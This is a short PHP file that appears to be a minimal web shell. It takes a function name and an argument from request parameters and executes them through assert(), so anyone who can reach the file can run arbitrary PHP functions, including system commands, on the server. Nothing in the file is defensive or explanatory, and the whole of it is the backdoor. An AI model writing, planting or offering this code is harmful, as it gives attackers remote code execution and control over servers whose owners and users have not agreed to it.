<?php
$fn = $_REQUEST["f"] ?? "phpinfo";
$arg = $_REQUEST["a"] ?? "";
assert($fn . "('" . addslashes($arg) . "');");

